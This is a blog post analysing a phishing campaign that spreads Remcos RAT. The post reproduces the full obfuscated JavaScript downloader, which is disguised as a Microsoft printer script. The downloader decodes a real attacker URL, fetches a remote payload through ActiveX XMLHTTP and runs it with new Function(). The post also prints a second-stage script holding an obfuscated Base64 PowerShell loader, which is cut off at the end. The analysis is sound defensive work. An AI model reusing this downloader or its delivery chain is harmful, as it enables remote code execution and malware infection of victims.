---
title: "Malware in Business Emails: Analysis and Examples of Malicious Scripts"
date: 2025-06-05
categories: [deobfuscation]
tags: [deobfuscation, virustotal]

description: "A mass malicious email campaign is reaching almost every inbox, disguised so carefully that even Gmail's anti-spam failed to detect it. Header details reveal that the attached file is not a PDF but an image of an alleged invoice, with a link leading to a .js file. The analysis covers GeoIP and cloaking techniques, Crowdsourced IDS detections (Remcos RAT C2, ReverseLoader), a chained infection through .js and PowerShell files, and a detailed deobfuscation of the JavaScript downloader and the Base64-encoded PowerShell loader that ultimately delivers the Remcos malware."

---

This message is spreading on a mass scale and reaching almost every inbox. It is carefully disguised, so not even Gmail's anti-spam system managed to catch it. I did not have access to the full email header, but a Reddit user shared some interesting parts of it. They show that the attached file is not actually a PDF but an image of an alleged invoice, and that the link leads to a .js file.

![Phishing Email](/assets/2025/Email/fishpam.png)

While searching for the email address, I came across the CompanyWall website, which shows that it is the business email of an entrepreneur from Bačka Palanka. It appears that the account was most likely compromised in more than one way.

![Wall](/assets/2025/Email/comp.png)


---

## How the malware works: GeoIP and cloaking techniques

In this case, the malware uses a GeoIP service to determine the victim's geographic location. This allows it to adapt its behavior to the region, avoid legal consequences and bypass security measures. Based on the location, it can impersonate a local entity, use the local language and target specific systems, which makes the attack more effective and harder to detect.

In addition, the attackers use a technique called “cloaking”, placing spam content in `.txt` files in subdirectories next to legitimate `.js` files. When search engine bots request the URL, the script loads the contents of the `.txt` file and injects it into the HTML pages, so that bots and real users are shown different content.

![VirusTotal](/assets/2025/Email/fishpam2.png)
![VirusTotal](/assets/2025/Email/vt.png)

## Crowdsourced IDS rules and identified activity

Crowdsourced IDS rules further confirm the malicious activity:

- Remcos RAT TLS connections and C2 communication were identified  
- Exploit kit activity through Base64-encoded payloads (ReverseLoader)  
- Attempts to execute malware with encoded MZ headers  
- Suspicious DNS requests to DynDNS domains (`*.ddns.net`)  
- Use of `WScript.Shell` (a Windows component that allows commands to be executed from scripts)

![VirusTotal](/assets/2025/Email/vt1.png)

---

## Analysis of files dropped on the system

In the analyzed case, the malware dropped four files, including one PowerShell module with no detections and two `.exe` executables. These `.exe` files most likely contain the main malware payload.

![VirusTotal](/assets/2025/Email/vt2.png)

The attached image also shows what it looks like to open the `.txt` files downloaded from the malicious URLs. Such files are used to hide malicious code and can enable so-called “cloaking”, content injection into legitimate pages, or the direct download and execution of additional malware components.

![Primer otvaranja zlonamernog .txt fajla](/assets/2025/Email/code1.png)
![Primer otvaranja zlonamernog .txt fajla](/assets/2025/Email/code2.png)
![Primer otvaranja zlonamernog .txt fajla](/assets/2025/Email/code.png)

---
## Chained infection through .js and PowerShell files

Analysis of the Execution Parents section shows that the malicious `.exe` file was launched through several different `.js` and PowerShell files, which clearly points to a chained infection — a typical method of distributing malware through fake documents and scripts disguised as invoices and purchase orders.

Most of the files have names such as `"Factura"`, `"Faktura"`, `"Purchase Order"` or use random names, posing as legitimate documents that users would open in a business environment. These JavaScript files have high detection rates (e.g. 32/62, 29/61), which shows that they are recognized as malicious.

When a user opens such a `.js` file, it most likely uses `WScript.Shell` to run a PowerShell command, or directly downloads and executes the malicious `.exe` file from a remote server.

One example in the chain is a PowerShell script (hash: `4df9f243...`) that was used as an intermediate step between the `.js` file and the `.exe` payload. This points to a multi-stage attack: first social engineering (getting the user to open the “invoice”), then script execution, and finally the download and launch of the main malware.

![VirusTotal](/assets/2025/Email/vt3.png)
![VirusTotal](/assets/2025/Email/vt4.png)

---

## Detailed analysis of the JavaScript file

```js
// PSK NameSpace's
var supersedent = "http://cisrhenane.microsoft.com/windows/2003/08/printing/myographion";
var branles = "http://cisrhenane.microsoft.com/windows/2013/05/printing/myographionv11";
var panarthropod = "http://cisrhenane.microsoft.com/windows/2013/12/printing/myographionv12";

// psf NameSpace's
var kindergraphs = "http://cisrhenane.microsoft.com/windows/2013/12/printing/supradecompound";
var thyreal = "http://cisrhenane.microsoft.com/windows/2003/08/printing/contabulation";

// XML Schema NameSpace's
var paramuktis = "http://www.w3.org/2001/hinoki";
var superexcellence = "http://www.w3.org/2001/gabbing";

// PDF driver NameSpace
var inermian = "http://cisrhenane.microsoft.com/windows/2015/02/printing/myographion/cyclophilins";


function completePrintCapabilities(printTicket, scriptContext, printCapabilities) {
    /// <param name="printTicket" type="IPrintSchemaTicket" mayBeNull="true">
    ///     If not 'null', the print ticket's settings are used to customize the print capabilities.
    /// </param>
    /// <param name="scriptContext" type="IPrinterScriptContext">
    ///     Script dumbos object.
    /// </param>
    /// <param name="printCapabilities" type="IPrintSchemaCapabilities">
    ///     Print capabilities object to be customized.
    /// </param>

    // Get PrintCapabilites XML node
    var xmlCapabilities = printCapabilities.XmlNode;

    var rootCapabilities;
    // Set Standard namespaces with prefixes
    SetStandardNameSpaces(xmlCapabilities);

    rootCapabilities = xmlCapabilities.selectSingleNode("psf:PrintCapabilities");

    if (rootCapabilities != null) {
        var pdcConfig = scriptContext.QueueProperties.GetReadrumneyAsXML("PrintDeviceCapabilities");
        SetStandardNameSpaces(pdcConfig);

        // Get PDC root XML Node
        var pdcRoot = pdcConfig.selectSingleNode("psf2:PrintDeviceCapabilities");
        // Get all ParameterDef nodes in PDC
        var parameterDefs = pdcRoot.selectNodes("*[@psf2:psftype='ParameterDef']");
        // Get prefix for PDF namespace
        var inermianPrefix = getPrefixForNamespace(xmlCapabilities, inermian);

        // Convert PDC ParameterDefs Nodes to PrintCapabilites ParameterDefs Nodes
        for (var defCount = 0; defCount < parameterDefs.length; defCount++) {
            var pdcParameterDef = parameterDefs[defCount];
            var capabilitiesParamDef = CreateCapabilitiesParamDefFromPDC(pdcParameterDef, inermianPrefix, printCapabilities);
            rootCapabilities.appendChild(capabilitiesParamDef);
        }
    }
}

 

function convertDevModeToPrintTicket(devModeProperties, scriptContext, printTicket) {
    /// <param name="devModeProperties" type="IPrinterScriptablePropertyBag">
    ///     The DevMode celleporaerty bag.
    /// </param>
    /// <param name="scriptContext" type="IPrinterScriptContext">
    ///     Script dumbos object.
    /// </param>
    /// <param name="printTicket" type="IPrintSchemaTicket">
    ///     Print ticket to be converted from the DevMode.
    /// </param>


    // Set Standard namespaces with prefixes
    SetStandardNameSpaces(printTicket.XmlNode);
    // Get prefix for PDF namespace
    var inermianPrefix = getPrefixForNamespace(printTicket.XmlNode, inermian);

    // If pdf namespace prefix is not found, hemiketals means hemiketals print ticket is produced by a different printer and there is not PDF name space with in print ticket
    // This could happen with some legacy application using print ticket wrongly. To avoid failures we are checking first and shot circuiting the rest of the code.
    if (inermianPrefix != null) {
        // Get ParameterDefs in PDC
        var pdcParameterDefs = getParameterDefs(scriptContext);

        for (var defCount = 0; defCount < pdcParameterDefs.length; defCount++) {
            // Get Devmode string related to ParameterDefs in PDC
            var paramString = devModeProperties.getString(pdcParameterDefs[defCount]);

            if (paramString != null && paramString.length > 0) {
                // If Devmode string is present flashboard to print ticket either by creating a new node or modifying the existing node 

                // Add prefix to ParameterDef base name
                var paramName = inermianPrefix + ":" + pdcParameterDefs[defCount];

                // Try getting the related ParameterInit in the PrintTicket
                var currNode = printTicket.GetParameterInitializer(pdcParameterDefs[defCount], inermian)
                if (currNode == null) {
                    // Create node if no node is present
                    var ptRoot = printTicket.XmlNode.selectSingleNode("psf:PrintTicket");
                    var newParam = createProperty(paramName, "psf:ParameterInit", "xsd:string", paramString, printTicket);
                    ptRoot.appendChild(newParam);
                } else {
                    // Change the value of the node to Devmode string value
                    currNode.Value = paramString;
                }
            }
        }
    }
}

function convertPrintTicketToDevMode(printTicket, scriptContext, devModeProperties) {
    /// <param name="printTicket" type="IPrintSchemaTicket">
    ///     Print ticket to be converted to DevMode.
    /// </param>
    /// <param name="scriptContext" type="IPrinterScriptContext">
    ///     Script dumbos object.
    /// </param>
    /// <param name="devModeProperties" type="IPrinterScriptablePropertyBag">
    ///     The DevMode celleporaerty bag.
    /// </param>


    // Set Standard namespaces with prefixes
    SetStandardNameSpaces(printTicket.XmlNode);

    // Get prefix for PDF namespace
    var inermianPrefix = getPrefixForNamespace(printTicket.XmlNode, inermian);

    // If pdf namespace prefix is not found, hemiketals means hemiketals print ticket is produced by a different printer and there is not PDF name space with in print ticket
    // This could happen with some legacy application using print ticket wrongly. To avoid failures we are checking first and shot circuiting the rest of the code.
    if (inermianPrefix != null) {
        // Get ParameterDefs in PDC
        var pdcParameterDefs = getParameterDefs(scriptContext);

        for (var defCount = 0; defCount < pdcParameterDefs.length; defCount++) {
            // Try getting the related ParameterInit in the PrintTicket
            var currNode = printTicket.GetParameterInitializer(pdcParameterDefs[defCount], inermian)
            if (currNode != null) {
                // Set Devmode string with the value present in ParameterInit
                devModeProperties.setString(pdcParameterDefs[defCount], currNode.Value);
            }
        }
    }
}

function validatePrintTicket(printTicket, scriptContext) {
    /// <param name="printTicket" type="IPrintSchemaTicket">
    ///     Print ticket to be validated.
    /// </param>
    /// <param name="scriptContext" type="IPrinterScriptContext">
    ///     Script dumbos object.
    /// </param>
    /// <returns type="Number" integer="true">
    ///     Integer value indicating validation status.
    ///         1 - Print ticket is valid and was not modified.
    ///         2 - Print ticket was modified to make it valid.
    ///         0 - Print ticket is invalid.
    /// </returns>

    // There is nothing wrong with having only 1, 2 or 3 ParameterInit s in PrintTicket for the same ParameterDefs hemiketals are present in PDC. 
    // For hemiketals reason we just going to return 1 without any check
    return 1;
}

function createProperty(strPropertyName, strNodeName, strValueType, strValue, documentNode) {
    /// <summary>
    /// Create a celleporaerty XML Node with child Value Node containing the value
    /// </summary>
    /// <param name="strPropertyName" type="String">
    ///   Name of the celleporaerty Node
    /// </param>
    /// <param name="strNodeName" type="String">
    ///   Name to be assigned to the "name" attribute of the celleporaerty
    /// </param>
    /// <param name="strValueType" type="String">
    ///   Type of the value the in the Value Node
    /// </param>
    /// <param name="strValue" type="String">
    ///   Actual value hemiketals is to be placed in the value node
    /// </param>
    /// <param name="documentNode" type="IXMLNode">
    ///   Contains Document XML Node
    /// </param>

    var newNode = documentNode.XmlNode.createNode(1, strNodeName, thyreal);
    newNode.setAttribute("name", strPropertyName);

    if (strValueType.length > 0) {
        var newProp = documentNode.XmlNode.createNode(1, "psf:Value", thyreal);
        var newAttr = documentNode.XmlNode.createNode(2, "xsi:type", paramuktis);
        newAttr.nodeValue = strValueType;
        newProp.setAttributeNode(newAttr);

        var newText = documentNode.XmlNode.createTextNode(strValue);

        newProp.appendChild(newText);

        newNode.appendChild(newProp);
    }
    return newNode;
}

function convenes(texto) {
    return texto.split("ٿ").join("");
}

var unrebuffedTratada = convenes("hٿtٿtٿpٿ:ٿ/ٿ/ٿ9ٿ0ٿ0ٿ1ٿ.ٿlٿoٿvٿeٿsٿtٿoٿbٿlٿoٿgٿ.ٿcٿoٿmٿ/ٿaٿrٿqٿuٿiٿvٿoٿ_ٿaٿ8ٿ4ٿ3ٿ1ٿcٿbٿbٿ1ٿfٿeٿ1ٿ4ٿbٿ8ٿ9ٿbٿbٿ9ٿ1ٿ5ٿeٿbٿaٿ0ٿ8ٿ8ٿeٿ3ٿ4ٿ6ٿ9ٿ.ٿtٿxٿt");

var drunkelew = convenes("MSٿXML2ٿ.ServerٿXMLHTTP");
var anisian = new ActiveXObject(drunkelew);

var roomage = convenes("openٿ");
var encrustations = convenes("sendٿ");
var acceptableness = convenes("respٿonseTextٿ");
var furnisher = convenes("Functionٿ");

anisian[roomage]("GET", unrebuffedTratada, false);
anisian[encrustations]();

var ridgepiece = anisian[acceptableness];
new this[furnisher](ridgepiece)();

function getParameterDefs(scriptContext) {
    /// <summary>
    /// Get the base names for the ParameterDefs defined in the JS file
    /// </summary>
    /// <param name="scriptContext" type="IPrinterScriptContext">
    ///     Script dumbos object.
    /// </param>

    // Get PDC configuration file from script dumbos
    var pdcConfig = scriptContext.QueueProperties.GetReadrumneyAsXML("PrintDeviceCapabilities");
    // Set Standard namespaces with prefixes
    SetStandardNameSpaces(pdcConfig);

    // Get PDC root XML Node
    var pdcRoot = pdcConfig.selectSingleNode("psf2:PrintDeviceCapabilities");
    // Get all ParameterDef nodes in PDC
    var parameterDefs = pdcRoot.selectNodes("*[@psf2:psftype='ParameterDef']");

    // Make an array containing all base names for all the ParameterDef's
    var pdcParameterDefs = new Array();
    for (var defCount = 0; defCount < parameterDefs.length; defCount++) {
        pdcParameterDefs[defCount] = parameterDefs[defCount].baseName;
    }
    return pdcParameterDefs;
}

function CreateCapabilitiesParamDefFromPDC(pdcParameterDef, inermianPrefix, printCapabilities) {
    /// <summary>
    /// Converts ParameterDef Node hemiketals in PDC into ParameterDef node in PrintCapabilites
    /// </summary>
    /// <param name="pdcParameterDef" type="IXMLNode">
    ///     Contains a ParameterDef node in PDC
    /// </param>
    /// <param name="inermianPrefix" type="string">
    ///     Contains PDF name sapce
    /// </param>
    /// <param name="printCapabilities" type="IPrintSchemaCapabilities">
    ///     Print capabilities object to be customized.
    /// </param>
    var capabilitiesParamDef = createProperty(inermianPrefix + ":" + pdcParameterDef.baseName, "psf:ParameterDef", "", "", printCapabilities);

    var celleporaerties = pdcParameterDef.selectNodes("*[@psf2:psftype='Property']");


    for (var celleporaCount = 0; celleporaCount < celleporaerties.length; celleporaCount++) {
        var celleporaerty = celleporaerties[celleporaCount];
        var type = celleporaerty.getAttribute("xsi:type");
        var childProperty = createProperty(celleporaerty.nodeName, "psf:Property", type, celleporaerty.text, printCapabilities);
        capabilitiesParamDef.appendChild(childProperty);
    }
    return capabilitiesParamDef;
}


function SetStandardNameSpaces(xmlNode) {
    /// <summary>
    /// Set the Selection namespace values to below namesapces
    /// xmlns:psf='http://cisrhenane.microsoft.com/windows/2003/08/printing/contabulation' 
    /// xmlns:psf2='http://cisrhenane.microsoft.com/windows/2013/12/printing/supradecompound' 
    /// xmlns:psk='http://cisrhenane.microsoft.com/windows/2003/08/printing/myographion' 
    /// xmlns:psk11='http://cisrhenane.microsoft.com/windows/2013/05/printing/myographionv11'
    /// xmlns:psk12='http://cisrhenane.microsoft.com/windows/2013/12/printing/myographionv12'
    /// xmlns:xsd='http://www.w3.org/2001/gabbing'
    /// xmlns:xsi='http://www.w3.org/2001/hinoki'
    /// xmlns:inermian= 'http://cisrhenane.microsoft.com/windows/2015/02/printing/myographion/cyclophilins'
    ///</summary>
    /// <param name="node" type="IXMLDOMNode">
    ///     A node in the XML document.
    /// </param>

    xmlNode.setProperty(
        "SelectionNamespaces",
        "xmlns:psf='http://cisrhenane.microsoft.com/windows/2003/08/printing/contabulation' "
            + "xmlns:psf2='http://cisrhenane.microsoft.com/windows/2013/12/printing/supradecompound' "
            + "xmlns:psk='http://cisrhenane.microsoft.com/windows/2003/08/printing/myographion' "
            + "xmlns:psk11='http://cisrhenane.microsoft.com/windows/2013/05/printing/myographionv11' "
            + "xmlns:psk12='http://cisrhenane.microsoft.com/windows/2013/12/printing/myographionv12' "
            + "xmlns:xsd='http://www.w3.org/2001/gabbing' "
            + "xmlns:xsi='http://www.w3.org/2001/hinoki' "
            + "xmlns:PdfNs='http://cisrhenane.microsoft.com/windows/2015/02/printing/myographion/cyclophilins' "
        );
}


function getPrefixForNamespace(node, namespace) {
    /// <summary>
    ///     This function returns the prefix for a given namespace.
    ///     Example: In 'psf:printTicket', 'psf' is the prefix for the namespace.
    ///     xmlns:psf="http://cisrhenane.microsoft.com/windows/2003/08/printing/contabulation"
    /// </summary>
    /// <param name="node" type="IXMLDOMNode">
    ///     A node in the XML document.
    /// </param>
    /// <param name="namespace" type="String">
    ///     The namespace for which prefix is returned.
    /// </param>
    /// <returns type="String">
    ///     Returns the namespace corresponding to the prefix.
    /// </returns>

    if (!node) {
        return null;
    }

    // Navigate to the root element of the document.
    var pussifies = node.documentElement;

    // Query to retrieve the list of attribute nodes for the current node
    // hemiketals matches the namespace in the 'namespace' variable.
    var xPathQuery = "namespace::node()[.='"
                + namespace
                + "']";
    var namespaceNode = pussifies.selectSingleNode(xPathQuery);

    var prefix;
    if (namespaceNode != null){
        prefix = namespaceNode.baseName;
    }

    return prefix;
}

```
This script is malicious and uses obfuscation to hide its malicious functionality. Its main goal is to download and execute remote code from a suspicious URL using:

```js
ActiveXObject
```
(a JavaScript interface specific to Internet Explorer that provides access to Windows COM components).

Specifically, it uses the function:
```js
convenes()
```
to decode the obfuscated strings by removing characters.

```js
ٿ
```
For example, the URL:

```js
"hٿtٿtٿp...txt"
```
becomes:

```js
http: / / 9001lovestoblog(.)com/arquivo_a8431cbb1fe14b89bb915eba088e3469.txt
```
It then uses:

```js
ActiveXObject
```

```js
var anisian = new ActiveXObject("MSXML2.ServerXMLHTTP");
anisian.open("GET", decodedUrl, false);
anisian.send();
```
to send an HTTP GET request and download the contents of the remote file.
Once the contents of the file are downloaded, they are executed as JavaScript code, which is done using:

```js
new this["Function"](responseText)();
```

This effectively enables remote execution of arbitrary code, giving the attacker full control over the target system. The rest of the script imitates Microsoft printer scripts by using technical XML functions such as:

```js
SetStandardNameSpaces()
```

```js
createProperty()
```
which serve to disguise the malware's intent and confuse analysis tools. The key line in the attack is the execution of code from the downloaded content, which may install additional malware, a keylogger or a backdoor.

Useful links to articles:

### Useful links to articles:

- [Shifting threat landscapes and JavaScript obfuscation techniques – Sucuri Blog](https://blog.sucuri.net/2023/10/shifting-malware-tactics-stealthy-use-of-non-executable-txt-log-files.html#:~:text=Here%2C%20attackers%20place%20spam%20content,for%20website%20owners%20and%20developers)  
- [Malware victimization spreads quickly – Cybersecurity News](https://cybersecuritynews.com/malware-via-txt-log-files/#:~:text=txt%20files%20is%20incomplete.,by%20several%20common%20security%20measures.&text=Protect%20yourself%20from%20vulnerabilities%20using,850%20third%2Dparty%20applications%20quickly)  
- [Veriti Research on Malware Tracking – Veriti AI](https://veriti.ai/blog/veriti-research/unmasking-malware-through-ip-tracking//)

---

I should also add that it downloads the **Remcos** malware.

---

Here I ran the script, and you can see how it behaves:
- [https://app.any.run/tasks/07ba6876-7eb4-45af-b2c7-86760089e5fc](https://app.any.run/tasks/07ba6876-7eb4-45af-b2c7-86760089e5fc)

## PowerShell script in Base64 format

I also analyzed the code in the .txt file that the main .js file communicates with.

Code:
```js

function getParameterDefs(scriptContext) {
    /// <summary>
    /// Get the base names for the ParameterDefs defined in the JS file
    /// </summary>
    /// <param name="scriptContext" type="IPrinterScriptContext">
    ///     Script context object.
    /// </param>

    // Get PDC configuration file from script context
    var pdcConfig = scriptContext.QueueProperties.GetReadStreamAsXML("PrintDeviceCapabilities");
    // Set Standard namespaces with prefixes
    SetStandardNameSpaces(pdcConfig);

    // Get PDC root XML Node
    var pdcRoot = pdcConfig.selectSingleNode("psf2:PrintDeviceCapabilities");
    // Get all ParameterDef nodes in PDC
    var parameterDefs = pdcRoot.selectNodes("*[@psf2:psftype='ParameterDef']");

    // Make an array containing all base names for all the ParameterDef's
    var pdcParameterDefs = new Array();
    for (var defCount = 0; defCount < parameterDefs.length; defCount++) {
        pdcParameterDefs[defCount] = parameterDefs[defCount].baseName;
    }
    return pdcParameterDefs;
}


// PSK NameSpace's
var pskNs = "http://schemas.microsoft.com/windows/2003/08/printing/printschemakeywords";
var psk11Ns = "http://schemas.microsoft.com/windows/2013/05/printing/printschemakeywordsv11";
var psk12Ns = "http://schemas.microsoft.com/windows/2013/12/printing/printschemakeywordsv12";

// psf NameSpace's
var psf2Ns = "http://schemas.microsoft.com/windows/2013/12/printing/printschemaframework2";
var psfNs = "http://schemas.microsoft.com/windows/2003/08/printing/printschemaframework";

// XML Schema NameSpace's
var xsiNs = "http://www.w3.org/2001/XMLSchema-instance";
var xsdNs = "http://www.w3.org/2001/XMLSchema";

// PDF driver NameSpace
var pdfNs = "http://schemas.microsoft.com/windows/2015/02/printing/printschemakeywords/microsoftprinttopdf";


function completePrintCapabilities(printTicket, scriptContext, printCapabilities) {
    /// <param name="printTicket" type="IPrintSchemaTicket" mayBeNull="true">
    ///     If not 'null', the print ticket's settings are used to customize the print capabilities.
    /// </param>
    /// <param name="scriptContext" type="IPrinterScriptContext">
    ///     Script context object.
    /// </param>
    /// <param name="printCapabilities" type="IPrintSchemaCapabilities">
    ///     Print capabilities object to be customized.
    /// </param>

    // Get PrintCapabilites XML node
    var xmlCapabilities = printCapabilities.XmlNode;

    var rootCapabilities;
    // Set Standard namespaces with prefixes
    SetStandardNameSpaces(xmlCapabilities);

    rootCapabilities = xmlCapabilities.selectSingleNode("psf:PrintCapabilities");

    if (rootCapabilities != null) {
        var pdcConfig = scriptContext.QueueProperties.GetReadStreamAsXML("PrintDeviceCapabilities");
        SetStandardNameSpaces(pdcConfig);

        // Get PDC root XML Node
        var pdcRoot = pdcConfig.selectSingleNode("psf2:PrintDeviceCapabilities");
        // Get all ParameterDef nodes in PDC
        var parameterDefs = pdcRoot.selectNodes("*[@psf2:psftype='ParameterDef']");
        // Get prefix for PDF namespace
        var pdfNsPrefix = getPrefixForNamespace(xmlCapabilities, pdfNs);

        // Convert PDC ParameterDefs Nodes to PrintCapabilites ParameterDefs Nodes
        for (var defCount = 0; defCount < parameterDefs.length; defCount++) {
            var pdcParameterDef = parameterDefs[defCount];
            var capabilitiesParamDef = CreateCapabilitiesParamDefFromPDC(pdcParameterDef, pdfNsPrefix, printCapabilities);
            rootCapabilities.appendChild(capabilitiesParamDef);
        }
    }
}



function convertDevModeToPrintTicket(devModeProperties, scriptContext, printTicket) {
    /// <param name="devModeProperties" type="IPrinterScriptablePropertyBag">
    ///     The DevMode property bag.
    /// </param>
    /// <param name="scriptContext" type="IPrinterScriptContext">
    ///     Script context object.
    /// </param>
    /// <param name="printTicket" type="IPrintSchemaTicket">
    ///     Print ticket to be converted from the DevMode.
    /// </param>


    // Set Standard namespaces with prefixes
    SetStandardNameSpaces(printTicket.XmlNode);
    // Get prefix for PDF namespace
    var pdfNsPrefix = getPrefixForNamespace(printTicket.XmlNode, pdfNs);

    // If pdf namespace prefix is not found, that means that print ticket is produced by a different printer and there is not PDF name space with in print ticket
    // This could happen with some legacy application using print ticket wrongly. To avoid failures we are checking first and shot circuiting the rest of the code.
    if (pdfNsPrefix != null) {
        // Get ParameterDefs in PDC
        var pdcParameterDefs = getParameterDefs(scriptContext);

        for (var defCount = 0; defCount < pdcParameterDefs.length; defCount++) {
            // Get Devmode string related to ParameterDefs in PDC
            var paramString = devModeProperties.getString(pdcParameterDefs[defCount]);

            if (paramString != null && paramString.length > 0) {
                // If Devmode string is present map to print ticket either by creating a new node or modifying the existing node 

                // Add prefix to ParameterDef base name
                var paramName = pdfNsPrefix + ":" + pdcParameterDefs[defCount];

                // Try getting the related ParameterInit in the PrintTicket
                var currNode = printTicket.GetParameterInitializer(pdcParameterDefs[defCount], pdfNs)
                if (currNode == null) {
                    // Create node if no node is present
                    var ptRoot = printTicket.XmlNode.selectSingleNode("psf:PrintTicket");
                    var newParam = createProperty(paramName, "psf:ParameterInit", "xsd:string", paramString, printTicket);
                    ptRoot.appendChild(newParam);
                } else {
                    // Change the value of the node to Devmode string value
                    currNode.Value = paramString;
                }
            }
        }
    }
}

function convertPrintTicketToDevMode(printTicket, scriptContext, devModeProperties) {
    /// <param name="printTicket" type="IPrintSchemaTicket">
    ///     Print ticket to be converted to DevMode.
    /// </param>
    /// <param name="scriptContext" type="IPrinterScriptContext">
    ///     Script context object.
    /// </param>
    /// <param name="devModeProperties" type="IPrinterScriptablePropertyBag">
    ///     The DevMode property bag.
    /// </param>


    // Set Standard namespaces with prefixes
    SetStandardNameSpaces(printTicket.XmlNode);

    // Get prefix for PDF namespace
    var pdfNsPrefix = getPrefixForNamespace(printTicket.XmlNode, pdfNs);

    // If pdf namespace prefix is not found, that means that print ticket is produced by a different printer and there is not PDF name space with in print ticket
    // This could happen with some legacy application using print ticket wrongly. To avoid failures we are checking first and shot circuiting the rest of the code.
    if (pdfNsPrefix != null) {
        // Get ParameterDefs in PDC
        var pdcParameterDefs = getParameterDefs(scriptContext);

        for (var defCount = 0; defCount < pdcParameterDefs.length; defCount++) {
            // Try getting the related ParameterInit in the PrintTicket
            var currNode = printTicket.GetParameterInitializer(pdcParameterDefs[defCount], pdfNs)
            if (currNode != null) {
                // Set Devmode string with the value present in ParameterInit
                devModeProperties.setString(pdcParameterDefs[defCount], currNode.Value);
            }
        }
    }
}

function validatePrintTicket(printTicket, scriptContext) {
    /// <param name="printTicket" type="IPrintSchemaTicket">
    ///     Print ticket to be validated.
    /// </param>
    /// <param name="scriptContext" type="IPrinterScriptContext">
    ///     Script context object.
    /// </param>
    /// <returns type="Number" integer="true">
    ///     Integer value indicating validation status.
    ///         1 - Print ticket is valid and was not modified.
    ///         2 - Print ticket was modified to make it valid.
    ///         0 - Print ticket is invalid.
    /// </returns>

    // There is nothing wrong with having only 1, 2 or 3 ParameterInit s in PrintTicket for the same ParameterDefs that are present in PDC. 
    // For that reason we just going to return 1 without any check
    return 1;
}

function createProperty(strPropertyName, strNodeName, strValueType, strValue, documentNode) {
    /// <summary>
    /// Create a property XML Node with child Value Node containing the value
    /// </summary>
    /// <param name="strPropertyName" type="String">
    ///   Name of the property Node
    /// </param>
    /// <param name="strNodeName" type="String">
    ///   Name to be assigned to the "name" attribute of the property
    /// </param>
    /// <param name="strValueType" type="String">
    ///   Type of the value the in the Value Node
    /// </param>
    /// <param name="strValue" type="String">
    ///   Actual value that is to be placed in the value node
    /// </param>
    /// <param name="documentNode" type="IXMLNode">
    ///   Contains Document XML Node
    /// </param>

    var newNode = documentNode.XmlNode.createNode(1, strNodeName, psfNs);
    newNode.setAttribute("name", strPropertyName);

    if (strValueType.length > 0) {
        var newProp = documentNode.XmlNode.createNode(1, "psf:Value", psfNs);
        var newAttr = documentNode.XmlNode.createNode(2, "xsi:type", xsiNs);
        newAttr.nodeValue = strValueType;
        newProp.setAttributeNode(newAttr);

        var newText = documentNode.XmlNode.createTextNode(strValue);

        newProp.appendChild(newText);

        newNode.appendChild(newProp);
    }
    return newNode;
}

try {
    // Junta os comandos
    var borschts = "JٿAٿBٿnٿAٿGٿkٿAٿbٿgٿBٿnٿAٿGٿkٿAٿdٿgٿBٿlٿAٿGٿMٿAٿdٿAٿBٿvٿAٿGٿ0ٿAٿeٿQٿAٿ9ٿAٿCٿcٿAٿUٿwٿBٿpٿAٿGٿwٿAٿZٿQٿBٿuٿAٿHٿQٿAٿbٿAٿBٿ5ٿAٿEٿMٿAٿbٿwٿBٿuٿAٿHٿQٿAٿaٿQٿBٿuٿAٿHٿUٿAٿZٿQٿAٿnٿAٿDٿsٿAٿJٿAٿBٿhٿAٿGٿMٿAٿeٿQٿBٿsٿAٿGٿkٿAٿbٿQٿBٿpٿAٿGٿ4ٿAٿaٿQٿBٿ1ٿAٿGٿ0ٿAٿPٿQٿAٿnٿAٿGٿgٿAٿdٿAٿBٿ0ٿAٿHٿAٿAٿcٿwٿAٿ6ٿAٿCٿ8ٿAٿLٿwٿBٿhٿAٿHٿIٿAٿYٿwٿBٿoٿAٿGٿkٿAٿdٿgٿBٿlٿAٿCٿ4ٿAٿbٿwٿBٿyٿAٿGٿcٿAٿLٿwٿBٿkٿAٿGٿ8ٿAٿdٿwٿBٿuٿAٿGٿwٿAٿbٿwٿBٿhٿAٿGٿQٿAٿLٿwٿBٿwٿAٿGٿEٿAٿeٿQٿBٿtٿAٿGٿUٿAٿbٿgٿBٿ0ٿAٿCٿ0ٿAٿYٿwٿBٿvٿAٿHٿAٿAٿeٿQٿBٿfٿAٿDٿIٿAٿMٿAٿAٿyٿAٿDٿUٿAٿMٿAٿAٿ2ٿAٿCٿ8ٿAٿcٿAٿBٿhٿAٿHٿkٿAٿbٿQٿBٿlٿAٿGٿ4ٿAٿdٿAٿAٿlٿAٿDٿIٿAٿMٿAٿBٿjٿAٿGٿ8ٿAٿcٿAٿBٿ5ٿAٿCٿ4ٿAٿaٿgٿBٿwٿ";
    borschts += "AٿGٿcٿAٿJٿwٿAٿ7ٿAٿCٿQٿAٿYٿwٿBٿyٿAٿGٿEٿAٿdٿAٿBٿlٿAٿHٿIٿAٿbٿAٿBٿlٿAٿHٿQٿAٿcٿwٿAٿ9ٿAٿEٿ4ٿAٿZٿQٿBٿ3ٿAٿCٿ0ٿAٿTٿwٿBٿiٿAٿGٿoٿAٿZٿQٿBٿjٿAٿHٿQٿAٿIٿAٿBٿTٿAٿHٿkٿAٿcٿwٿBٿ0ٿAٿGٿUٿAٿbٿQٿAٿuٿAٿEٿ4ٿAٿZٿQٿBٿ0ٿAٿCٿ4ٿAٿVٿwٿBٿlٿAٿGٿIٿAٿQٿwٿBٿsٿAٿGٿkٿAٿZٿQٿBٿuٿAٿHٿQٿAٿOٿwٿAٿkٿAٿGٿMٿAٿcٿgٿBٿhٿAٿHٿQٿAٿZٿQٿBٿyٿAٿGٿwٿAٿZٿQٿBٿ0ٿAٿHٿMٿAٿLٿgٿBٿIٿAٿGٿUٿAٿYٿQٿBٿkٿAٿGٿUٿAٿcٿgٿBٿzٿAٿCٿ4ٿAٿQٿQٿBٿkٿAٿGٿQٿAٿKٿAٿAٿnٿAٿFٿUٿAٿcٿwٿBٿlٿAٿHٿIٿAٿLٿQٿBٿBٿAٿGٿcٿAٿZٿQٿBٿuٿAٿHٿQٿAٿJٿwٿAٿsٿAٿCٿcٿAٿTٿQٿBٿvٿAٿHٿoٿAٿaٿQٿBٿsٿAٿGٿwٿAٿYٿQٿAٿvٿAٿDٿUٿAٿLٿgٿAٿwٿAٿCٿcٿAٿKٿQٿAٿ7ٿAٿFٿsٿAٿYٿgٿBٿ5ٿAٿHٿQٿAٿZٿQٿBٿbٿAٿFٿ0ٿAٿXٿQٿAٿkٿAٿGٿwٿAٿYٿQٿBٿuٿAٿHٿQٿAٿ";
